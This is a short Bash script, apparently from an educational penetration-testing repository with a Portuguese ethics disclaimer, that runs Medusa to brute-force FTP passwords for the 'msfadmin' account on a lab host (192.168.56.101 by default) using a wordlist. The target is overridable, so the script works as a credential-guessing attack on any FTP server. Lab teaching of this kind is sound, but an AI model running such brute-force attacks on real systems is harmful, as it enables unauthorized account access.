#!/usr/bin/env bash
set -euo pipefail

# ------------------------------------------------------------------------------
# AVISO ÉTICO E LEGAL
# Este script é destinado exclusivamente a uso educacional em ambiente isolado,
# próprio e autorizado (laboratório de testes). É proibido executar contra
# sistemas de terceiros sem autorização formal e por escrito. O autor deste
# repositório não executou ataques na criação deste material; os resultados
# devem ser obtidos pelo aluno apenas em seu próprio laboratório.
# ------------------------------------------------------------------------------

SCRIPT_DIR="$(cd -- "$(dirname -- "${BASH_SOURCE[0]}")" && pwd)"
ROOT_DIR="$(dirname -- "$SCRIPT_DIR")"

ALVO="${ALVO:-192.168.56.101}"
WL="${WL:-$ROOT_DIR/wordlists/senhas_ftp.txt}"
USUARIO="${USUARIO:-msfadmin}"

[[ -r "$WL" ]] || { printf 'Erro: wordlist não encontrada ou ilegível: %s\n' "$WL" >&2; exit 1; }

printf 'Comando a ser executado:\n'
printf 'medusa -h %q -u %q -P %q -M ftp -t 4 -F\n' "$ALVO" "$USUARIO" "$WL"
printf '\nObservação: opcionalmente, adicione -e ns para testar senha vazia e senha igual ao usuário.\n\n'

set +e
medusa -h "$ALVO" -u "$USUARIO" -P "$WL" -M ftp -t 4 -F
rc=$?
set -e

if [[ "$rc" -eq 0 ]]; then
  printf 'Medusa finalizado: credencial encontrada (veja a saída acima).\n'
else
  printf 'Medusa finalizado com código %d. Isso pode indicar que nenhuma credencial foi encontrada ou que ocorreu um erro de execução/rede. Verifique a saída acima.\n' "$rc" >&2
fi

exit "$rc"
